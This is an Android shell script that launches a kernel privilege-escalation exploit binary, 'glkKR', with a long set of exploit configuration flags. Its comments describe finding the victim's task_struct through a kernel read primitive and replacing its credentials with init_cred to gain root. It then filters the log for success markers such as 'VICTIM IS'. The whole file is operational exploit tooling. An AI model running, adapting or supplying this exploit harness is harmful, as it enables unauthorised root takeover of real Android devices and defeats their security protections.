#!/system/bin/sh
# L5 with the task-list walk: find the victim's task_struct through the 4-byte
# kread (poolsize data redirect), then cred=init_cred -> verify -> pid=0.
#   $1 = tag
cd /data/local/tmp || exit 1
TAG=${1:-w1}
LOG=/data/local/tmp/wk_$TAG.log
echo "tag=$TAG boot_id=$(cat /proc/sys/kernel/random/boot_id)"
env GLK_L5=1 GLK_TASK_WALK=1 GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 900 ./glkKR --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
rc=$?
echo "rc=$rc"
grep -E 'child_pid|L5 walk|L5:|child uid|VICTIM IS|did not report' "$LOG" | tail -22
